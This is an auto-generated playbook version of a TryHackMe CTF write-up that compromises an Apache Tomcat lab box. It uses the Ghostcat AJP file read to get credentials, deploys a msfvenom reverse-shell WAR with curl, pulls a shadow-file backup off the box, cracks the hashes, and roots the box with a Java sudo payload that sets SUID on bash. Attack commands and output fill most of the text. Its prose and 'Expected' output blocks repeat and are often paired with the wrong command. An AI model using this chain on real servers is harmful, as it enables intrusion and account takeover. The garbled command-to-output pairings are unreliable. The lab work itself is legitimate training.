# VulnNet: dotjar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4249252A640AF914`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/VulnNet-dotjar/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-dotjar/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe VulnNet: dotjar room, you'll learn: Exploiting Apache Tomcat and Apache JServ Protocol, writing a Java programme to escalate privilege, Docker breakout and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this TryHackMe VulnNet: dotjar room, you'll learn: Exploiting Apache Tomcat and Apache JServ Protocol, writing a Java programme to escalate privilege, Docker breakout and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for VulnNet: dotjar and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- Apache JServ Protocol (AJP) on Port 8009
- HTTP on Port 8080
- Initial Foothold

## Tools

curl, wget, netcat, socat, python, file, john, git, docker

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened:

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:37:51(HKT)]
└> export RHOSTS={target_ip}
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:37:54(HKT)]
└> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT     STATE SERVICE REASON         VERSION
8009/tcp open  ajp13   syn-ack ttl 63 Apache Jserv (Protocol v1.3)
| ajp-methods: 
|_  Supported methods: GET HEAD POST OPTIONS
8080/tcp open  http    syn-ack ttl 63 Apache Tomcat 9.0.30
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/9.0.30
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS

### analysis: Apache JServ Protocol (AJP) on Port 8009

AJP is a wire protocol. It an optimized version of the HTTP protocol to allow a standalone web server such as Apache to talk to Tomcat. Historically, Apache has been much faster than Tomcat at serving static content. The idea is to let Apache serve the static content when possible, but proxy the request to Tomcat for Tomcat related content. According to HackTricks, If the AJP port is exposed, Tomcat might be susceptible to the Ghostcat vulnerability. Ghostcat is a LFI vulnerability, but somewhat

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:46:26(HKT)]
└> searchsploit -m 48143
  Exploit: Apache Tomcat - AJP 'Ghostcat File Read/Inclusion
      URL: https://www.exploit-db.com/exploits/48143
     Path: /usr/share/exploitdb/exploits/multiple/webapps/48143.py
    Codes: CVE-2020-1938
 Verified: False
File Type: Python script, ASCII text executable
Copied to: /root/ctf/thm/ctf/VulnNet-dotjar/48143.py
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:46:23(HKT)]
└> searchsploit apache tomcat      
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
[...]
Apache Tomcat - AJP 'Ghostcat File Read/Inclusion                    | multiple/webapps/48143.py
Apache Tomcat - AJP 'Ghostcat' File Read/Inclusion (Metasploit)      | multiple/webapps/49039.rb
[...]
...
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:50:03(HKT)]
└> python2 48143.py $RHOSTS
Getting resource at ajp13://{target_ip}:8009/asdf
----------------------------
[...]
  VulnNet Entertainment
  
     VulnNet Dev Regulations - mandatory
 
1. Every VulnNet Entertainment dev is obligated to follow the rules described herein according to the contract you signed.
2. Every web application you develop and its source code stays here and is not subject to unauthorized self-publication.
-- Your work will be reviewed by our web experts and

### analysis: HTTP on Port 8080

Adding a new host to /etc/hosts: Home page: An Apache Tomcat home page, and it's version is 9.0.30. Now, since we have a credentials, we can try to login to the "Manager App": As expected, it needs HTTP basic authentication. Let's type the credentials that we've found: It's correct, but the webdev account doesn't have access to the manager app. How about the "Host Manager"? It worked!! However, nothing we can do... As we can't deploy a .war file to execute code.

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|13:40:45(HKT)]
└> echo "$RHOSTS vulnnet-dotjar.thm" >> /etc/hosts
```

### exploitation: Initial Foothold

Let's take a step back. In the Ghostcat LFI exploit, we found webdev credentials, and it says: "GUI access is disabled for security reasons." Which means we couldn't access to the manager app. After fumbling around, I found that although we don't have access to the GUI one, we can still deploy a .war file to the manager app via curl! According to HackTricks, we can do this via: Let's do that! Generating a WAR reverse shell via msfvenom: Deploy the WAR reverse shell via curl: Setup a nc listener:

```bash
# tomcat6-admin (debian) or tomcat6-admin-webapps (rhel) has to be installed

# deploy under "path" context path
curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"

# undeploy
curl "http://tomcat:Password@localhost:8080/manager/text/undeploy?path=/monshell"
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|14:48:20(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 33058
whoami;hostname;id;ip a
web
vulnnet-dotjar
uid=1001(web) gid=1001(web) groups=1001(web)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:c1:df:0d:d2:ad brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2901sec preferred_lft 2901sec
    inet6 fe80::c1:dfff:fe0d:d2ad/64 scope link 
       valid_lft forever preferred_lft forever

### exploitation: Initial Foothold (command 2)

Let's take a step back. In the Ghostcat LFI exploit, we found webdev credentials, and it says: "GUI access is disabled for security reasons." Which means we couldn't access to the manager app. After fumbling around, I found that although we don't have access to the GUI one, we can still deploy a .war file to the manager app via curl! According to HackTricks, we can do this via: Let's do that! Generating a WAR reverse shell via msfvenom: Deploy the WAR reverse shell via curl: Setup a nc listener:

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|14:41:07(HKT)]
└> msfvenom -p java/jsp_shell_reverse_tcp LHOST=tun0 LPORT=443 -f war -o revshell.war
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|14:48:20(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 33058
whoami;hostname;id;ip a
web
vulnnet-dotjar
uid=1001(web) gid=1001(web) groups=1001(web)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:c1:df:0d:d2:ad brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2901sec preferred_lft 2901sec
    inet6 fe80::c1:dfff:fe0d:d2ad/64 scope link 
       valid_lft forever preferred_lft forever

### exploitation: Initial Foothold (command 3)

Let's take a step back. In the Ghostcat LFI exploit, we found webdev credentials, and it says: "GUI access is disabled for security reasons." Which means we couldn't access to the manager app. After fumbling around, I found that although we don't have access to the GUI one, we can still deploy a .war file to the manager app via curl! According to HackTricks, we can do this via: Let's do that! Generating a WAR reverse shell via msfvenom: Deploy the WAR reverse shell via curl: Setup a nc listener:

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|14:41:43(HKT)]
└> curl --upload-file revshell.war -u 'webdev:{Redacted}' 'http://vulnnet-dotjar.thm:8080/manager/text/deploy?path=/revshell'
OK - Deployed application at context path [/revshell]
```

**Expected:** ┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|14:48:20(HKT)]
└> nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 33058
whoami;hostname;id;ip a
web
vulnnet-dotjar
uid=1001(web) gid=1001(web) groups=1001(web)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:c1:df:0d:d2:ad brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global dynamic eth0
       valid_lft 2901sec preferred_lft 2901sec
    inet6 fe80::c1:dfff:fe0d:d2ad/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: web to jdk-admin

Let's do some basic enumerations! System users: Found 2 system user: jdk-admin, web Listening ports: /etc/shadow backup in /var/backup: Let's transfer the shadow-backup-alt.gz to our attacker machine! Then use gunzip to decompress the gz file: It's a /etc/shadow file! Let's crack those password hashes: Cracked user jdk-admin password! Let's Switch User to jdk-admin: I'm user jdk-admin! user.txt:

```bash
web@vulnnet-dotjar:/$ ss -tunlp
NetidState  Recv-Q  Send-Q         Local Address:Port    Peer Address:Port
udp  UNCONN 0       0                    0.0.0.0:5353         0.0.0.0:*
udp  UNCONN 0       0                    0.0.0.0:49400        0.0.0.0:*
udp  UNCONN 0       0              {target_ip}%lo:53           0.0.0.0:*
udp  UNCONN 0       0         {target_ip}%eth0:68           0.0.0.0:*
udp  UNCONN 0       0                       [::]:5353            [::]:*
udp  UNCONN 0       0                       [::]:38227           [::]:*
tcp  LISTEN 0       128            {target_ip}%lo:53           0.0.0.0:*
tcp  LISTEN 0       1         [::ffff:127.0.0.1]:8005               *:*     users:(("java",pid=408,fd=85))
tcp  LISTEN 0       100                        *:8009               *:*     users:(("java",pid=408,fd=69))
tcp  LISTEN 0       100                        *:8080               *:*     users:(("java",pid=408,fd=63))
```

**Expected:** web@vulnnet-dotjar:/$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
jdk-admin:x:1000:1000:jdk-admin,,,:/home/jdk-admin:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash

web@vulnnet-dotjar:/$ ls -lah /home
total 16K
drwxr-xr-x  4 root      root      4.0K Jan 15  2021 .
drwxr-xr-x 23 root      root      4.0K Jan 15  2021 ..
drwxr-x--- 17 jdk-admin jdk-admin 4.0K Jan 31  2021 jdk-admin
drwxr-xr-x  4 web       web       4.0K Jan 16  2021 web
...
web@vulnnet-dotjar:/$ ls -lah /var/backups/
total 2.6M
drwxr-xr-x  2 root root   4.0K Jan 23 08:13 .
drwxr-xr-x 13 root root   4.0K Jan 15  2021 ..
[...]
-rw-------  1 root root    857 Jan 15  2021 group.bak
-rw-------  1 root shadow  711 Jan 15  2021 gshadow.bak
-rw-------  1 root root   1.8K Jan 15  2021 passwd.bak
-rw-r--r--  1 root root    485 Jan 16  2021 shadow-backup-alt.gz
-rw-------  1 root shadow 1.2K Jan 16  2021 shadow.bak
...
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|15:17:34(HKT)]
└> cat shadow-backup-alt                        
root:$6$F{Redacted}:18643:0:99999:7:::
[...]
jdk-admin:$6$P{Redacted}:18643:0:99999:7:::
web:$6$hmf.N2Bt$F{Redacted}:18643:0:99999:7:::
...
┌[root♥siunam]-(~/ctf/thm/c

### analysis: web to jdk-admin (command 2)

Let's do some basic enumerations! System users: Found 2 system user: jdk-admin, web Listening ports: /etc/shadow backup in /var/backup: Let's transfer the shadow-backup-alt.gz to our attacker machine! Then use gunzip to decompress the gz file: It's a /etc/shadow file! Let's crack those password hashes: Cracked user jdk-admin password! Let's Switch User to jdk-admin: I'm user jdk-admin! user.txt:

```bash
web@vulnnet-dotjar:/$ cd /var/backups/
web@vulnnet-dotjar:/var/backups$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

**Expected:** web@vulnnet-dotjar:/$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
jdk-admin:x:1000:1000:jdk-admin,,,:/home/jdk-admin:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash

web@vulnnet-dotjar:/$ ls -lah /home
total 16K
drwxr-xr-x  4 root      root      4.0K Jan 15  2021 .
drwxr-xr-x 23 root      root      4.0K Jan 15  2021 ..
drwxr-x--- 17 jdk-admin jdk-admin 4.0K Jan 31  2021 jdk-admin
drwxr-xr-x  4 web       web       4.0K Jan 16  2021 web
...
web@vulnnet-dotjar:/$ ls -lah /var/backups/
total 2.6M
drwxr-xr-x  2 root root   4.0K Jan 23 08:13 .
drwxr-xr-x 13 root root   4.0K Jan 15  2021 ..
[...]
-rw-------  1 root root    857 Jan 15  2021 group.bak
-rw-------  1 root shadow  711 Jan 15  2021 gshadow.bak
-rw-------  1 root root   1.8K Jan 15  2021 passwd.bak
-rw-r--r--  1 root root    485 Jan 16  2021 shadow-backup-alt.gz
-rw-------  1 root shadow 1.2K Jan 16  2021 shadow.bak
...
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|15:17:34(HKT)]
└> cat shadow-backup-alt                        
root:$6$F{Redacted}:18643:0:99999:7:::
[...]
jdk-admin:$6$P{Redacted}:18643:0:99999:7:::
web:$6$hmf.N2Bt$F{Redacted}:18643:0:99999:7:::
...
┌[root♥siunam]-(~/ctf/thm/c

### analysis: web to jdk-admin (command 3)

Let's do some basic enumerations! System users: Found 2 system user: jdk-admin, web Listening ports: /etc/shadow backup in /var/backup: Let's transfer the shadow-backup-alt.gz to our attacker machine! Then use gunzip to decompress the gz file: It's a /etc/shadow file! Let's crack those password hashes: Cracked user jdk-admin password! Let's Switch User to jdk-admin: I'm user jdk-admin! user.txt:

```bash
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|15:16:31(HKT)]
└> wget http://$RHOSTS:8000/shadow-backup-alt.gz
```

**Expected:** web@vulnnet-dotjar:/$ cat /etc/passwd | grep '/bin/bash'
root:x:0:0:root:/root:/bin/bash
jdk-admin:x:1000:1000:jdk-admin,,,:/home/jdk-admin:/bin/bash
web:x:1001:1001:,,,:/home/web:/bin/bash

web@vulnnet-dotjar:/$ ls -lah /home
total 16K
drwxr-xr-x  4 root      root      4.0K Jan 15  2021 .
drwxr-xr-x 23 root      root      4.0K Jan 15  2021 ..
drwxr-x--- 17 jdk-admin jdk-admin 4.0K Jan 31  2021 jdk-admin
drwxr-xr-x  4 web       web       4.0K Jan 16  2021 web
...
web@vulnnet-dotjar:/$ ls -lah /var/backups/
total 2.6M
drwxr-xr-x  2 root root   4.0K Jan 23 08:13 .
drwxr-xr-x 13 root root   4.0K Jan 15  2021 ..
[...]
-rw-------  1 root root    857 Jan 15  2021 group.bak
-rw-------  1 root shadow  711 Jan 15  2021 gshadow.bak
-rw-------  1 root root   1.8K Jan 15  2021 passwd.bak
-rw-r--r--  1 root root    485 Jan 16  2021 shadow-backup-alt.gz
-rw-------  1 root shadow 1.2K Jan 16  2021 shadow.bak
...
┌[root♥siunam]-(~/ctf/thm/ctf/VulnNet-dotjar)-[2023.01.23|15:17:34(HKT)]
└> cat shadow-backup-alt                        
root:$6$F{Redacted}:18643:0:99999:7:::
[...]
jdk-admin:$6$P{Redacted}:18643:0:99999:7:::
web:$6$hmf.N2Bt$F{Redacted}:18643:0:99999:7:::
...
┌[root♥siunam]-(~/ctf/thm/c

### analysis: jdk-admin to root

Sudo permission: As you can see, user jdk-admin can run /usr/bin/java -jar *.jar as root! Now, since it enables us to execute any .jar file, we can create our own evil .jar file!! (From this blog) This Java code will add a SUID sticky bit to /bin/bash, which allows us to spawn a root Bash shell. Create an evil Java file: Compile it: (From this blog) Java Archive (JAR) it: Execute it via sudo: Verify the payload worked: It worked! Let's spawn a root Bash shell! I'm root! :D

```java
import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;

public class Main {
    public static void main(String[] args) {
        try {
            Process process = Runtime.getRuntime().exec("chmod +s /bin/bash");

            StringBuilder output = new StringBuilder();

            BufferedReader reader = new BufferedReader(
                    new InputStreamReader(process.getInputStream()));

            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line + "\n");
            }

            int exitVal = process.waitFor();
            if (exitVal == 0) {
                System.out.println("Success!");
                System.out.println(output);
                System.exit(0);
            } else {
                //abnormal...
            }

        } catch (IOException e) {
            e.printStackTrace();
        } catch (InterruptedException e) {
            e.printStackTrace();
        }
    }
}
```

**Expected:** jdk-admin@vulnnet-dotjar:/var/backups$ sudo -l
[...]
Password: 
<REDACTED_SECRET> Defaults entries for jdk-admin on vulnnet-dotjar:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jdk-admin may run the following commands on vulnnet-dotjar:
    (root) /usr/bin/java -jar *.jar
...
jdk-admin@vulnnet-dotjar:/tmp$ javac Main.java
jdk-admin@vulnnet-dotjar:/tmp$ ls -lah
[...]
-rw-rw-r--  1 jdk-admin jdk-admin 1.4K Jan 23 08:50 Main.class
...
jdk-admin@vulnnet-dotjar:/tmp$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotjar
uid=1000(jdk-admin) gid=1000(jdk-admin) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(jdk-admin)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:1a:e0:76:d2:87 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}

### analysis: jdk-admin to root (command 2)

Sudo permission: As you can see, user jdk-admin can run /usr/bin/java -jar *.jar as root! Now, since it enables us to execute any .jar file, we can create our own evil .jar file!! (From this blog) This Java code will add a SUID sticky bit to /bin/bash, which allows us to spawn a root Bash shell. Create an evil Java file: Compile it: (From this blog) Java Archive (JAR) it: Execute it via sudo: Verify the payload worked: It worked! Let's spawn a root Bash shell! I'm root! :D

```bash
jdk-admin@vulnnet-dotjar:/var/backups$ cd /tmp
jdk-admin@vulnnet-dotjar:/tmp$ nano Main.java
```

**Expected:** jdk-admin@vulnnet-dotjar:/var/backups$ sudo -l
[...]
Password: 
<REDACTED_SECRET> Defaults entries for jdk-admin on vulnnet-dotjar:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jdk-admin may run the following commands on vulnnet-dotjar:
    (root) /usr/bin/java -jar *.jar
...
jdk-admin@vulnnet-dotjar:/tmp$ javac Main.java
jdk-admin@vulnnet-dotjar:/tmp$ ls -lah
[...]
-rw-rw-r--  1 jdk-admin jdk-admin 1.4K Jan 23 08:50 Main.class
...
jdk-admin@vulnnet-dotjar:/tmp$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotjar
uid=1000(jdk-admin) gid=1000(jdk-admin) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(jdk-admin)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:1a:e0:76:d2:87 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}

### analysis: jdk-admin to root (command 3)

Sudo permission: As you can see, user jdk-admin can run /usr/bin/java -jar *.jar as root! Now, since it enables us to execute any .jar file, we can create our own evil .jar file!! (From this blog) This Java code will add a SUID sticky bit to /bin/bash, which allows us to spawn a root Bash shell. Create an evil Java file: Compile it: (From this blog) Java Archive (JAR) it: Execute it via sudo: Verify the payload worked: It worked! Let's spawn a root Bash shell! I'm root! :D

```bash
jdk-admin@vulnnet-dotjar:/tmp$ jar cfe Main.jar Main Main.class
```

**Expected:** jdk-admin@vulnnet-dotjar:/var/backups$ sudo -l
[...]
Password: 
<REDACTED_SECRET> Defaults entries for jdk-admin on vulnnet-dotjar:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User jdk-admin may run the following commands on vulnnet-dotjar:
    (root) /usr/bin/java -jar *.jar
...
jdk-admin@vulnnet-dotjar:/tmp$ javac Main.java
jdk-admin@vulnnet-dotjar:/tmp$ ls -lah
[...]
-rw-rw-r--  1 jdk-admin jdk-admin 1.4K Jan 23 08:50 Main.class
...
jdk-admin@vulnnet-dotjar:/tmp$ /bin/bash -p
bash-4.4# whoami;hostname;id;ip a
root
vulnnet-dotjar
uid=1000(jdk-admin) gid=1000(jdk-admin) euid=0(root) egid=0(root) groups=0(root),24(cdrom),1000(jdk-admin)
1: lo:  mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0:  mtu 9001 qdisc fq_codel state UP group default qlen 1000
    link/ether 02:1a:e0:76:d2:87 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/VulnNet-dotjar/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/VulnNet-dotjar/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
